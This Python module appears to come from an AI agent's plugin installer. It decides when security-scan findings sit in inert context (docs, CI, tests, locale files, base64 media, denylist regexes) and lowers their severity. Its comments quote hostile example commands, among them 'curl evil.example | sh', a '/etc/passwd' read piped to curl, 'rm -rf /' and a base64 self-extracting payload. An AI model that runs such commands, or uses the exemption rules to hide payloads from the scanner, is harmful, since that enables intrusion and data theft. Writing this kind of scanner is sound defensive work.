"""Context demotions for plugin install-scan findings (``hermes_cli.plugins_install_scan``).

The threat regexes in ``tools.skills_guard`` are written for a SKILL.md the agent will execute
verbatim. A plugin repository is a codebase: the same text sits in READMEs, test fixtures, JSON
scenery, denylists and regex literals, where it cannot run on the host at install time. Each
helper here recognises one such *class* of inert context and lowers the finding one step or to
informational. Nothing is deleted — every finding stays in the report with file and line — and
nothing here applies to a bundled skill's own ``SKILL.md`` / ``skills/`` tree, which the agent
does read as instructions. Every function is a pure predicate on (finding, line, path).
"""
from __future__ import annotations

import ast
import base64
import binascii
import bisect
import itertools
import re
from pathlib import Path
from typing import Optional

from tools.skills_guard import _COMPILED_THREAT_PATTERNS, Finding

# pattern id -> compiled regex, to locate a finding's token on its full source line.
_PATTERN_BY_ID = {pid: rx for rx, pid, *_ in _COMPILED_THREAT_PATTERNS}

# One severity step down; ``medium``/``low`` are already informational (verdict-neutral).
STEP_DOWN = {"critical": "high", "high": "medium"}

# ── (1) documentation prose ──────────────────────────────────────────────────────────────────
# A README/AGENTS.md/docs page describing a command, a refused path (``~/.ssh`` in a denylist
# table) or an uninstall step is not the plugin's runtime behaviour. Command- and path-shaped
# findings there step down once (critical→high, high→medium): a doc line can never on its own
# hard-block an install. Agent-facing shapes keep full severity because the prose IS the
# payload for them: every ``injection`` pattern, the Markdown exfil/context patterns, the
# agent-config edits, ``curl | sh`` install one-liners (a README is where those live), an
# ``authorized_keys`` append, and a leaked provider key (a real secret is a real leak anywhere).
DOC_PROSE_EXTENSIONS = {".md", ".txt", ".rst", ".html"}
_PROSE_KEEPS_FULL_SEVERITY_CATEGORIES = {"injection", "credential_exposure"}
_PROSE_KEEPS_FULL_SEVERITY_IDS = {
    "context_exfil", "send_to_url", "md_image_exfil", "md_link_exfil", "ssh_backdoor",
    "curl_pipe_shell", "wget_pipe_shell", "curl_pipe_python",
    "agent_config_mod", "agent_config_mod_shell", "agent_config_contract", "agent_config_ref",
    "hermes_config_mod", "hermes_config_mod_shell", "hermes_config_ref",
    "other_agent_config_mod", "other_agent_config_mod_shell", "other_agent_config_ref",
}
# Agent instruction surfaces inside a plugin — a bundled skill tree and the post-install note
# the agent is shown — are executed as instructions, so they get no prose cap.
_AGENT_INSTRUCTION_DIRS = {"skills", "optional-skills"}
_AGENT_INSTRUCTION_FILES = {"skill.md", "after-install.md"}


def is_doc_prose(rel_path: str) -> bool:
    """A documentation file that the loader never executes and the agent never runs as a skill."""
    p = Path(rel_path)
    if p.suffix.lower() not in DOC_PROSE_EXTENSIONS or p.name.lower() in _AGENT_INSTRUCTION_FILES:
        return False
    return not any(part.lower() in _AGENT_INSTRUCTION_DIRS for part in p.parts[:-1])


# A repository's CI pipeline (``.github/workflows/*.yml``) runs on the forge's runner, never on the
# host that installs the plugin, and the agent never reads it as instructions. Its ``os.environ``
# reads (``RUNNER_TEMP``, ``GITHUB_ENV``) and ``pip install`` steps are the CI's own plumbing, so
# it takes the same one-step prose cap as a README: visible, confirmable, never a hard block on
# its own. Only the workflow directory proper — a ``.github/scripts/*.py`` is real code.
_CI_WORKFLOW_SUFFIXES = {".yml", ".yaml"}


def is_ci_workflow(rel_path: str) -> bool:
    """A forge CI workflow definition: ``.github/workflows/<name>.yml`` or a GitLab ``.gitlab-ci.yml``.
    Both run on the forge's runner, never on the host that installs the plugin, and the agent never
    reads them as instructions, so they take the README prose cap (``os.environ`` reads, ``pip install``
    steps and ``curl | sh`` of a CI tool are the pipeline's own plumbing)."""
    p = Path(rel_path)
    if p.name.lower() == ".gitlab-ci.yml":
        return True
    return (len(p.parts) == 3 and p.parts[0].lower() == ".github" and p.parts[1].lower() == "workflows"
            and p.suffix.lower() in _CI_WORKFLOW_SUFFIXES)


def is_agent_facing(finding: Finding) -> bool:
    """A shape whose prose IS the payload (injection, agent-config edit, install one-liner, leaked key)."""
    return (finding.category in _PROSE_KEEPS_FULL_SEVERITY_CATEGORIES
            or finding.pattern_id in _PROSE_KEEPS_FULL_SEVERITY_IDS)


def prose_cap(finding: Finding) -> Optional[str]:
    """Stepped-down severity for a command/path-shaped finding in documentation, else None."""
    return None if is_agent_facing(finding) else STEP_DOWN.get(finding.severity)


# ── (1c) documented ``curl | sh`` of a known installer ───────────────────────────────────────
# ``curl_pipe_shell`` keeps full severity in prose because a README — and a CI workflow — is exactly
# where a malicious download-and-execute one-liner would be planted (``curl evil.example | sh`` in a
# ``.github/workflows`` step stays ``high``). The documented, non-attack shape is a pipe whose URL is a
# NAMED trusted installer: Hermes' own ``install.sh``, a named upstream runtime (``ollama.com``,
# ``bun.sh``, ``get.docker.com``, ``sh.rustup.rs`` …), a named dev-tool CLI (``app.factory.ai``), or a
# GitHub ``raw`` URL whose path is an ``install`` script. That lands at medium (a note). An unpinned /
# unknown third-party domain — the attack shape — keeps full severity, in README, code, OR CI.
_PIPE_TO_SHELL_IDS = {"curl_pipe_shell", "wget_pipe_shell", "curl_pipe_python"}
_URL_IN_LINE = re.compile(r'https?://([^\s/"\'`)]+)([^\s"\'`)]*)')
_TRUSTED_INSTALLER_HOSTS = {
    "hermes-agent.nousresearch.com", "ollama.com", "bun.sh",
    "get.docker.com", "sh.rustup.rs", "deno.land", "astral.sh", "app.factory.ai",
}


def _is_trusted_installer_url(host: str, path: str) -> bool:
    host = host.lower()
    if host in _TRUSTED_INSTALLER_HOSTS:
        return True
    # A GitHub raw URL is user-controlled, so only an ``install``-named script path qualifies
    # (``.../scripts/install.sh``, ``.../install-plugin.sh``), never an arbitrary payload.
    return host == "raw.githubusercontent.com" and "install" in path.lower()


def is_trusted_installer_pipe(finding: Finding, line: str) -> bool:
    """A ``curl|sh`` finding whose every ``http(s)://`` URL is a named trusted installer — a documented
    install step, not an attack. An unknown domain anywhere on the line disqualifies the whole line."""
    if finding.pattern_id not in _PIPE_TO_SHELL_IDS:
        return False
    urls = [(m.group(1), m.group(2)) for m in _URL_IN_LINE.finditer(line)]
    return bool(urls) and all(_is_trusted_installer_url(h, p) for h, p in urls)


# ── (1b) language-pack catalogs ─────────────────────────────────────────────────────────────
# ``locales/<lang>[.tui|.desktop].yaml`` in a ``provides_locales`` plugin is user-facing UI text
# the loader reads as string leaves and shows to a human; nothing in it is executed or edits a
# file, so the agent-config/hermes-config family steps down like any other prose (the bundled
# ``en.yaml`` itself matches ``updating: "... AGENTS.md"``). Injection shapes and leaked keys
# keep full severity: a pack can still carry model-directed text.
_CATALOG_STEPS_DOWN_IDS = {
    "agent_config_mod", "agent_config_mod_shell", "agent_config_contract", "agent_config_ref",
    "hermes_config_mod", "hermes_config_mod_shell", "hermes_config_ref",
    "other_agent_config_mod", "other_agent_config_mod_shell", "other_agent_config_ref",
}
_LOCALE_CATALOG_SUFFIXES = {".yaml", ".yml"}


def is_locale_catalog(rel_path: str) -> bool:
    """A ``locales/<name>.yaml`` catalog at the plugin root."""
    p = Path(rel_path)
    return len(p.parts) == 2 and p.parts[0].lower() == "locales" and p.suffix.lower() in _LOCALE_CATALOG_SUFFIXES


def catalog_cap(finding: Finding) -> Optional[str]:
    """Stepped-down severity for a finding inside a locale catalog, else None. The agent-config family
    is a translated UI STATUS STRING there (``updating: "… AGENTS.md …"``) — the pack cannot write a
    file — so it caps to a note (medium), not merely one step; other shapes take the one-step prose cap."""
    if finding.pattern_id in _CATALOG_STEPS_DOWN_IDS:
        rank = {"low": 0, "medium": 1, "high": 2, "critical": 3}
        return finding.severity if rank.get(finding.severity, 0) <= rank["medium"] else "medium"
    return prose_cap(finding)


# A README "Uninstall" section removing the plugin's OWN install directory under ``~/.hermes`` is the one
# destructive shape that is harmless by construction: one ``rm``, every operand rooted at
# ``$HOME``/``${HOME}``/``~`` + ``/.hermes/`` with a plain segment path and a plain leaf — no glob, no
# ``..``, nothing chained. Documented shapes: ``plugins/<name>`` / ``skills/<name>``, a profile-scoped
# ``profiles/<profile>/{plugins,roles,...}/<name>``, ``desktop-plugins/<name>``, and the plugin's own
# data dir ``~/.hermes/<name>`` — and up to a few such operands on one line (``rm -rf ~/.hermes/profiles/N/plugins/crew
# ~/.hermes/profiles/N/roles/crew``). It lands at medium (a note). A wider target (``$HOME``, ``$HOME/.hermes``,
# ``$HOME/.hermes/plugins/*``) only gets the generic prose step (high, caution) and the same line in a ``.sh``
# stays critical (#115353).
_UNINSTALL_HOME = r'(?:\$HOME|\$\{HOME\}|~)/\.hermes'


def _uninstall_operand(group: str) -> str:
    """One ``~/.hermes/<segments>/<leaf>`` operand, optionally quoted (quote tracked by *group*)."""
    return (rf'(?P<{group}>["\']?)' + _UNINSTALL_HOME
            + rf'(?:/[A-Za-z0-9][A-Za-z0-9._-]*)+/?(?P={group})')


# ``rm`` plus one or more such operands on the line (``crew`` deletes a plugins dir and a roles dir):
# distinct capture-group names so the optional-quote backreferences do not collide.
_SELF_UNINSTALL_RM = re.compile(
    r'^(?:\$\s*)?rm\s+(?:-[a-zA-Z]+\s+)*'
    + _uninstall_operand("q0")
    + r'(?:\s+' + _uninstall_operand("q1") + r')*'
    + r'\s*(?:#.*)?$'
)

# The same shape embedded in a backtick code span mid-prose (``… When you're done, `rm -rf
# ~/.hermes/profiles/lancedb-demo` removes all trace``): the span must contain ONLY the ``rm`` and its
# ``~/.hermes`` operands and then close (no chaining, no ``&&``, no trailing command), so a chained or
# force-push example (``rm -rf ~/x && git push --force``) does not qualify.
_SELF_UNINSTALL_RM_IN_SPAN = re.compile(
    r'`(?:\$\s*)?rm\s+(?:-[a-zA-Z]+\s+)*'
    + _uninstall_operand("q2")
    + r'(?:\s+' + _uninstall_operand("q3") + r')*\s*`'
)


def is_self_uninstall_doc(finding: Finding, line: str) -> bool:
    if finding.pattern_id != "destructive_home_rm":
        return False
    stripped = line.strip()
    return (_SELF_UNINSTALL_RM.match(stripped) is not None
            or _SELF_UNINSTALL_RM_IN_SPAN.search(line) is not None)


# ── (2) test trees and fixtures ──────────────────────────────────────────────────────────────
# Test code and fixtures deliberately hold hostile strings (``rm -rf /`` in a DENY table,
# ``/etc/passwd`` in a traversal probe, a fake ``sk-`` key in a redaction corpus) to prove the
# plugin rejects them. They are still scanned — ``from .tests import evil`` would run — but a
# finding there steps down once, so a fixture cannot hard-block and a string-only fixture is
# a note. A root-level test dir (``tests/``, ``fixtures/``) or the unambiguous dunder names at any
# depth (``src/__tests__/``), plus test-file naming (``foo.test.js``, ``test_foo.py``, and the
# plural ``tests_state.py`` / ``state_tests.py`` a single-module plugin uses when it has no
# ``tests/`` dir); a nested ``src/spec/handler.py`` is runtime code and gets no cap.
TEST_TREE_DIRS = {"tests", "test", "testing", "spec", "specs", "fixtures"}
_TEST_DIRS_ANY_DEPTH = {"__tests__", "__fixtures__", "__mocks__"}
_TEST_FILE_NAME = re.compile(r"^(?:tests?_[^/]*|[^/]*_tests?\.[^./]+|[^/]*\.(?:test|spec)\.[^./]+)$", re.IGNORECASE)


# In a test file, a hostile string that is only DATA — quoted, with no exec verb on the line
# (``verdict_for("rm -rf /")``, ``("/etc/passwd", "DENY")``) — is a note; a fixture file that is
# not code at all (``corpus.json``) likewise. ``os.system('rm -rf /')`` or ``open('/etc/passwd')``
# in a test still steps down only once: the line executes when imported.
_EXEC_ON_LINE = re.compile(
    r"\b(?:system|popen|run|call|check_output|check_call|Popen|exec|execv\w*|spawn\w*|eval|execSync|execFile\w*"
    r"|spawnSync|child_process|source|os\.startfile|open)\s*\(|\$\(|(?<![\w\\])`", re.IGNORECASE)


# In Python/JS/TS a quote never runs a command, so ``$(whoami)`` or a backtick INSIDE a string
# literal (``'; rm -rf / ; $(whoami) `id`'`` in a hostile-input table) is data, not an exec marker;
# the call that would run it (``os.system(``, ``exec(``) sits outside the literal and still counts.
# Shell-like files keep the raw line: there ``"$(id)"`` executes inside double quotes.
_QUOTES_NEVER_EXECUTE_SUFFIXES = {".py", ".pyi", ".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx"}

# An exec call whose FIRST argument is a string literal runs that literal: ``os.system('rm -rf /')``,
# ``open('/etc/passwd')``, ``exec("code")``. A test dispatcher that passes the hostile string as a
# LATER argument or nested in a dict — ``call(core.detail, "/etc/passwd")``, ``call('read_file',
# {'path': '/etc/passwd'})`` — hands it as data to a mock and does not run it. ``call``/``run`` are in
# the exec list for ``subprocess.call``/``.run``, but a bare test helper named ``call()`` collides with
# it; keying on first-argument position distinguishes the two without dropping a real exec.
_EXEC_CALL_OPEN = re.compile(
    r"\b(?:system|popen|run|call|check_output|check_call|Popen|exec|execv\w*|spawn\w*|eval|execSync"
    r"|execFile\w*|spawnSync|source|os\.startfile|open)\s*\(\s*", re.IGNORECASE)


def _exec_first_arg_literal_spans(line: str, spans: list[tuple[int, int]]) -> list[tuple[int, int]]:
    """Literal spans that sit as the direct first argument of an exec call (``open('<lit>')``)."""
    out = []
    for m in _EXEC_CALL_OPEN.finditer(line):
        span = next(((a, b) for a, b in spans if a == m.end()), None)
        if span is not None:
            out.append(span)
    return out


def _executes(line: str, rel_path: str) -> bool:
    if Path(rel_path).suffix.lower() in _QUOTES_NEVER_EXECUTE_SUFFIXES:
        line = _LITERAL_SPANS.sub(lambda m: m.group(0)[0] + " " * (len(m.group(0)) - 2) + m.group(0)[-1], line)
    return _EXEC_ON_LINE.search(line) is not None


def is_inert_fixture_line(finding: Finding, line: str, is_code: bool, rel_path: str = "") -> bool:
    """The finding's text is quoted test data that nothing on the line runs: every hit is inside a
    string literal, and no such literal is the direct first argument of an exec call. A literal passed
    as a later argument / nested in a dict to a test dispatcher (``call(x, "/etc/passwd")``) is data;
    ``open('/etc/passwd')`` — the literal as open's first arg — executes and is not inert."""
    if not is_code:
        return True
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    hits = list(rx.finditer(line)) if rx else []
    if not hits:
        return False
    spans = [m.span() for m in _LITERAL_SPANS.finditer(line)]
    exec_arg_spans = _exec_first_arg_literal_spans(line, spans)
    # A non-call exec marker on the line (``$(`` substitution, a shell backtick, a bare ``exec_marker``
    # with no literal first arg, e.g. ``os.system(payload)`` naming a variable) still executes.
    non_literal_exec = _executes(line, rel_path) and not _EXEC_CALL_OPEN.search(line)

    def quoted_data(h: re.Match[str]) -> bool:
        span = next(((a, b) for a, b in spans if a <= h.start() and h.end() <= b), None)
        return span is not None and span not in exec_arg_spans

    return not non_literal_exec and all(quoted_data(h) for h in hits)


def is_test_tree(rel_path: str) -> bool:
    p = Path(rel_path)
    return (
        (len(p.parts) > 1 and p.parts[0].lower() in TEST_TREE_DIRS)
        or any(part.lower() in _TEST_DIRS_ANY_DEPTH for part in p.parts[:-1])
        or _TEST_FILE_NAME.match(p.name) is not None
    )


# ── (3) base64 media data ────────────────────────────────────────────────────────────────────
# ``encoded_exfil`` (``base64 … env``) fires on a data URI whose payload happens to contain the
# letters "env" (PNG scenery, embedded fonts). Decode the head of the blob and sniff it: a
# known image/font/audio/document magic number means the bytes are an asset, not an encoder
# call, and the finding drops to informational (kept in the report).
_BASE64_RUN = re.compile(r"(?:base64,)?([A-Za-z0-9+/]{24,}={0,2})")
_MEDIA_MAGIC = (
    b"\x89PNG", b"\xff\xd8\xff", b"GIF8", b"RIFF", b"wOFF", b"wOF2", b"OTTO", b"\x00\x01\x00\x00",
    b"ttcf", b"BM", b"%PDF", b"\x00\x00\x01\x00", b"<svg", b"<?xml", b"ID3", b"OggS", b"fLaC", b"\x1a\x45\xdf\xa3",
)


def _decoded_head(blob: str) -> bytes:
    head = blob[:16]
    head = head[: len(head) - len(head) % 4]
    try:
        return base64.b64decode(head, validate=True)
    except (binascii.Error, ValueError):
        return b""


def is_base64_media(line: str) -> bool:
    """The line's first long base64 run decodes to a recognised media/document header."""
    for m in _BASE64_RUN.finditer(line):
        if _decoded_head(m.group(1)).startswith(_MEDIA_MAGIC):
            return True
    return False


# ── (3b) a base64 encode→decode round-trip of a freshly-created archive ─────────────────────────
# ``base64_decode_pipe`` flags ``base64 -d | tar`` as the embedded-payload attack (``tail "$0" |
# base64 -d | tar x`` self-extracts a blob the scanner never sees). A base64 TRANSPORT of a
# freshly-made archive — ``tar czf - … | base64 … | base64 -d | tar xzf - -C "$DEST"`` over SSH — is
# data movement: the archive is CREATED on the line (``tar c…``) and the base64 is an ENCODE feeding a
# matching DECODE (round-trip), not an opaque embedded blob. Such a line is a note. The embedded-blob
# attack (decode only, no ``tar c``/no prior ``base64`` encode) keeps full severity.
_B64_ROUNDTRIP = re.compile(
    r'\bbase64\b(?![^\n|;&]*(?:-[a-z]*d[a-z]*|--decode))[^\n]*\|[^\n]*'
    r'\bbase64\s+(?:-[^\s|]+\s+)*?(?:-[a-z]*d[a-z]*|--decode)\b', re.IGNORECASE)
_TAR_CREATE = re.compile(r'\btar\s+(?:-?-?create\b|-?-?c[a-z]*f?\b|c[a-z]*f?\b)', re.IGNORECASE)


def is_base64_archive_roundtrip(finding: Finding, line: str) -> bool:
    """A ``base64_decode_pipe`` line that both CREATES an archive (``tar c``) and does a base64
    encode→decode round-trip — a transport, not an opaque embedded payload."""
    if finding.pattern_id != "base64_decode_pipe":
        return False
    return bool(_B64_ROUNDTRIP.search(line)) and bool(_TAR_CREATE.search(line))


# ── (5)/(6) alternation tokens inside string or regex literals in code ──────────────────────
# ``sudo`` in ``/clarify|approval|sudo|secret/.test(value)`` classifies an event name; ``env|``
# in ``re.compile(r"(?:api[_-]?key|…|env|headers)")`` is a redaction regex; ``"printenv",`` in
# ``_READ_ONLY_COMMANDS = frozenset({"pwd", "ls", …, "printenv"})`` is a denylist/allowlist entry;
# ``mkfs`` in ``re.compile(r"\b(?:rm|rmdir|shred|mkfs|dd)\b")`` is a guard plugin's OWN denylist
# (an un-overridable ``dangerous`` on the plugin whose job is to refuse that command).
# The shape that is inert is narrow: the word sits inside a quoted string or regex literal AND is
# either an alternation member (``|sudo|``, ``(sudo|``, ``|env|``) or the ENTIRE literal
# (``"printenv"``, ``'sudo'``) on a line that executes nothing. A command string such as
# ``"sudo apt install x"``, ``"env | grep KEY"`` or ``"mkfs.ext4 /dev/sda1"`` inside a
# ``subprocess.run(...)`` literal is how an attack is written and never qualifies. Only
# word-shaped patterns are eligible.
_LITERAL_SPANS = re.compile(
    r"""(?P<s>[rRbBuUfF]{0,2}"(?:[^"\\\n]|\\.)*"|[rRbBuUfF]{0,2}'(?:[^'\\\n]|\\.)*'|`(?:[^`\\\n]|\\.)*`)"""
    r"""|(?P<rx>(?<![\w)\]])/(?:[^/\\\n\[]|\\.|\[(?:[^\]\\\n]|\\.)*\])+/[dgimsuvy]*(?![A-Za-z]))"""  # js regex literal
)
# The regex-literal branch accepts only real JS flags: with ``[a-z]*`` a bare Unix path lexed as a
# literal (``/etc/`` + flags ``passwd``) and an unquoted ``cat /etc/passwd | curl …`` in a test
# script scored as inert data.
_PATTERN_TOKEN = {
    "sudo_usage": re.compile(r"\bsudo\b"), "dump_all_env": re.compile(r"printenv|env\s*\|"),
    "format_filesystem": re.compile(r"\bmkfs\b"),
}


def _is_alternation_member(line: str, start: int, end: int) -> bool:
    before = line[start - 1] if start > 0 else ""
    after = line[end] if end < len(line) else ""
    return before in "|(" or after in "|)"


def _is_whole_literal(line: str, start: int, end: int, span: tuple[int, int]) -> bool:
    """The token is the entire quoted content of the literal it sits in (``"printenv"``)."""
    a, b = span
    return start == a + 1 and end == b - 1 and line[a] in "\"'`" and not _EXEC_ON_LINE.search(line)


def is_regex_alternation_token(finding: Finding, line: str) -> bool:
    """Every occurrence of the finding's token sits inside a literal as an alternation member
    or as the whole literal (a list entry) on a line that executes nothing."""
    token = _PATTERN_TOKEN.get(finding.pattern_id)
    if token is None:
        return False
    spans = [m.span() for m in _LITERAL_SPANS.finditer(line)]
    hits = list(token.finditer(line))

    def inert(h: re.Match[str]) -> bool:
        if " " in h.group(0):
            return False
        span = next(((a, b) for a, b in spans if a <= h.start() and h.end() <= b), None)
        if span is None:
            return False
        return _is_alternation_member(line, h.start(), h.end()) or _is_whole_literal(line, h.start(), h.end(), span)

    return bool(hits) and all(inert(h) for h in hits)


# ── (5a) does a Python string literal reach a command-execution call? ─────────────────────────
# A literal is data only if nothing runs it. Which line it sits on says nothing about that: the call
# can open lines earlier (``subprocess.run(\n    "sudo chmod 777 /opt/app",\n    shell=True)``) or take
# it through a name (``CMD = "…"`` … ``os.system(CMD)``). ``LiteralFlow`` answers from the parse tree:
# a SINK is a call whose callee is an exec verb (the ``_EXEC_CALL_OPEN`` list minus ``open``, plus
# ``getoutput``/``create_subprocess_*``) or a name bound to one (``s = os.system``, ``from os import
# system as s``), that passes ``shell=…``, a computed callee naming an exec verb or process module
# (``getattr(os, "system")(…)``), or a function/class whose parameter reaches a sink. A literal REACHES
# a sink when it sits anywhere inside a sink's arguments, or inside a value bound to a name (assignment,
# ``for``/``with`` target, a ``.append(…)`` on it, a ``return`` of the function) that itself reaches
# one, transitively. Names resolve by Python scope (``_Scopes``); attributes match by attribute name
# file-wide, which over-approximates (more literals reach), never under. A file that does not parse
# gives no flow, and every literal-based exemption then stays off.
PYTHON_SUFFIXES = {".py", ".pyi"}
_REGEX_MODULES = {"re", "regex"}
_REGEX_FUNCS = {"compile", "search", "match", "fullmatch", "sub", "subn", "split", "findall", "finditer"}
_FUNC_NODES = (ast.FunctionDef, ast.AsyncFunctionDef)
# Modules whose members run processes, and exec verbs ``_EXEC_CALL_OPEN`` (a line regex) does not list.
_PROCESS_MODULES = {"os", "subprocess", "pty", "posix", "nt", "commands", "builtins", "__builtins__",
                    "__import__", "importlib"}
_EXTRA_EXEC_VERBS = {"getoutput", "getstatusoutput", "create_subprocess_shell", "create_subprocess_exec"}
# ``open(path)`` reads a file; it runs nothing, so it is no sink for a command string.
_NON_COMMAND_VERBS = {"open"}
_RECEIVERS = {"self", "cls"}
# ``parts.append("sudo …")`` binds the argument into ``parts``; other method calls do not.
_MUTATORS = {"append", "extend", "insert", "add", "update", "appendleft", "extendleft", "setdefault"}


def _leaf_name(node: ast.AST) -> Optional[str]:
    """``x`` → x, ``a.b.x`` → x, ``x[0]``/``*x`` → leaf of x; other expressions have none."""
    while isinstance(node, (ast.Subscript, ast.Starred)):
        node = node.value
    if isinstance(node, ast.Name):
        return node.id
    return node.attr if isinstance(node, ast.Attribute) else None


def _raw_names(node: ast.AST) -> set[str]:
    """Every identifier an expression mentions (``P.pattern`` → P, pattern), unresolved."""
    return {n.id for n in ast.walk(node) if isinstance(n, ast.Name)} | {
        n.attr for n in ast.walk(node) if isinstance(n, ast.Attribute)}


def _is_exec_verb(name: str) -> bool:
    return name in _EXTRA_EXEC_VERBS or (
        name not in _NON_COMMAND_VERBS and _EXEC_CALL_OPEN.fullmatch(name + "(") is not None)


def _is_exec_name(name: str) -> bool:
    return name in _PROCESS_MODULES or _is_exec_verb(name)


def _mentions_exec(node: ast.AST) -> bool:
    """The expression names an exec verb or process module, as an identifier or a string
    (``os.system``, ``getattr(os, "system")``, ``__import__("subprocess").run``)."""
    return any(_is_exec_name(n) for n in _raw_names(node)) or any(
        isinstance(n, ast.Constant) and isinstance(n.value, str) and _is_exec_name(n.value)
        for n in ast.walk(node))


def _is_exec_callable(value: ast.AST) -> bool:
    """``os.system`` itself, or ``getattr(…)``/``partial(…)`` over an exec verb (not a call's result:
    ``name = os.path.basename(p)`` binds a string)."""
    if isinstance(value, (ast.Name, ast.Attribute)):
        return _is_exec_verb(_leaf_name(value) or "")
    return (isinstance(value, ast.Call) and _leaf_name(value.func) in {"getattr", "partial"}
            and _mentions_exec(value))


def _exec_aliases(tree: ast.AST) -> set[str]:
    """Names bound to an exec callable: ``run_it = os.system``, ``from os import system as s``,
    ``sh = functools.partial(subprocess.run, shell=True)``."""
    out: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.ImportFrom):
            out.update(a.asname or a.name for a in node.names if _is_exec_verb(a.name))
        elif isinstance(node, ast.Assign) and _is_exec_callable(node.value):
            out.update(_leaf_name(t) or "" for t in node.targets)
    return out


def _is_exec_sink(call: ast.Call, aliases: set[str]) -> bool:
    if not isinstance(call.func, (ast.Name, ast.Attribute)):
        return _mentions_exec(call.func)  # computed callee: getattr(os, "system")(...)
    name = _leaf_name(call.func) or ""
    return (_is_exec_verb(name) or name in aliases
            or any(kw.arg == "shell" for kw in call.keywords))


_Key = tuple[object, str]    # (defining scope id, name), or ("attr", name) for an attribute


class _Scopes:
    """Enough Python name resolution to tell one function's ``cmd`` from another's: a name resolves
    to the innermost enclosing function that binds it (assignment, parameter, loop/with/except target,
    import, nested ``def``), else to the module; a class body is not visible from its methods. An
    attribute (``self.cmd``, ``P.pattern``) keys on its attribute name alone, file-wide."""

    def __init__(self, tree: ast.Module):
        self.module = tree
        self.scope_of: dict[int, ast.AST] = {}
        self.parent: dict[int, Optional[ast.AST]] = {id(tree): None}
        self.local: dict[int, set[str]] = {id(tree): set()}
        self.outer: dict[int, set[str]] = {}     # global / nonlocal declarations
        stack: list[tuple[ast.AST, ast.AST]] = [(tree, tree)]
        while stack:
            node, scope = stack.pop()
            self.scope_of[id(node)] = scope
            inner = scope
            if node is not scope and isinstance(node, _SCOPE_NODES):
                if not isinstance(node, ast.Lambda):
                    self.local[id(scope)].add(node.name)
                self.parent[id(node)], self.local[id(node)], inner = scope, set(), node
            self._bind(node, inner)
            stack.extend((c, inner) for c in ast.iter_child_nodes(node))

    def _bind(self, node: ast.AST, scope: ast.AST) -> None:
        names = self.local[id(scope)]
        if isinstance(node, ast.Name) and not isinstance(node.ctx, ast.Load):
            names.add(node.id)
        elif isinstance(node, ast.arg):
            names.add(node.arg)
        elif isinstance(node, ast.alias):
            names.add(node.asname or node.name.split(".")[0])
        elif isinstance(node, ast.ExceptHandler) and node.name:
            names.add(node.name)
        elif isinstance(node, (ast.Global, ast.Nonlocal)):
            self.outer.setdefault(id(scope), set()).update(node.names)

    def key(self, name: str, scope: ast.AST) -> _Key:
        s: Optional[ast.AST] = scope
        while s is not None:
            visible = s is scope or not isinstance(s, ast.ClassDef)
            if visible and name in self.local[id(s)] and name not in self.outer.get(id(s), ()):
                return (id(s), name)
            s = self.parent[id(s)]
        return (id(self.module), name)

    def reads(self, node: ast.AST) -> set[_Key]:
        """Every name/attribute an expression reads; ``self``/``cls`` stand for no one value."""
        return {self.key(n.id, self.scope_of[id(n)]) for n in ast.walk(node)
                if isinstance(n, ast.Name) and n.id not in _RECEIVERS} | {
            ("attr", n.attr) for n in ast.walk(node) if isinstance(n, ast.Attribute)}

    def targets(self, target: ast.AST) -> set[_Key]:
        """What a binding target writes: ``x``, ``a.b.x``, ``x[0]``, ``*x``, ``(x, y)``."""
        if isinstance(target, (ast.Tuple, ast.List)):
            return set().union(*(self.targets(e) for e in target.elts))
        while isinstance(target, (ast.Subscript, ast.Starred)):
            target = target.value
        if isinstance(target, ast.Name):
            return {self.key(target.id, self.scope_of[id(target)])}
        return {("attr", target.attr)} if isinstance(target, ast.Attribute) else set()

    def callees(self, fn: ast.FunctionDef | ast.AsyncFunctionDef) -> set[_Key]:
        """The callee keys that run *fn*'s body: its name where defined, its attribute name, and its
        class name for a method (``Runner(cmd)`` runs ``__init__``)."""
        where = self.scope_of[id(fn)]
        out = {self.key(fn.name, where), ("attr", fn.name)}
        if isinstance(where, ast.ClassDef):
            out |= {self.key(where.name, self.scope_of[id(where)]), ("attr", where.name)}
        return out


_SCOPE_NODES = (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda, ast.ClassDef)


def _params(fn: ast.FunctionDef | ast.AsyncFunctionDef | ast.Lambda) -> list[str]:
    a = fn.args
    return [p.arg for p in [*a.posonlyargs, *a.args, *a.kwonlyargs, a.vararg, a.kwarg] if p is not None]


def _bindings(tree: ast.AST, sc: _Scopes) -> list[tuple[set[_Key], ast.AST]]:
    """(keys bound, value they are bound from) for every binding form a command can travel through."""
    out: list[tuple[set[_Key], ast.AST]] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Assign):
            out.append((set().union(*(sc.targets(t) for t in node.targets)), node.value))
        elif isinstance(node, (ast.AnnAssign, ast.AugAssign, ast.NamedExpr)) and node.value is not None:
            out.append((sc.targets(node.target), node.value))
        elif isinstance(node, (ast.For, ast.AsyncFor, ast.comprehension)):
            out.append((sc.targets(node.target), node.iter))
        elif isinstance(node, ast.withitem) and node.optional_vars is not None:
            out.append((sc.targets(node.optional_vars), node.context_expr))
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr in _MUTATORS:
            owner = sc.targets(node.func.value)    # parts.append("sudo"), cmd.extend([...])
            out.extend((owner, a) for a in [*node.args, *(k.value for k in node.keywords)])
        elif isinstance(node, (ast.Return, ast.Yield, ast.YieldFrom)) and node.value is not None:
            fn = sc.scope_of[id(node)]
            if isinstance(fn, _FUNC_NODES):
                out.append((sc.callees(fn), node.value))
    return out


def _callables(tree: ast.AST, sc: _Scopes) -> list[tuple[set[_Key], ast.FunctionDef | ast.AsyncFunctionDef | ast.Lambda]]:
    """(callee keys that run the body, the function) per ``def`` and per lambda bound to a name."""
    out: list[tuple[set[_Key], ast.FunctionDef | ast.AsyncFunctionDef | ast.Lambda]] = []
    for node in ast.walk(tree):
        if isinstance(node, _FUNC_NODES):
            out.append((sc.callees(node), node))
        elif isinstance(node, ast.Assign) and isinstance(node.value, ast.Lambda):
            out.append((set().union(*(sc.targets(t) for t in node.targets)), node.value))
    return out


def _string_nodes(tree: ast.AST) -> list[ast.expr]:
    """Outermost string literals (an f-string's own parts are inside it)."""
    inner = {id(v) for n in ast.walk(tree) if isinstance(n, ast.JoinedStr) for v in ast.walk(n) if v is not n}
    return [n for n in ast.walk(tree) if id(n) not in inner and (
        isinstance(n, ast.JoinedStr) or (isinstance(n, ast.Constant) and isinstance(n.value, (str, bytes))))]


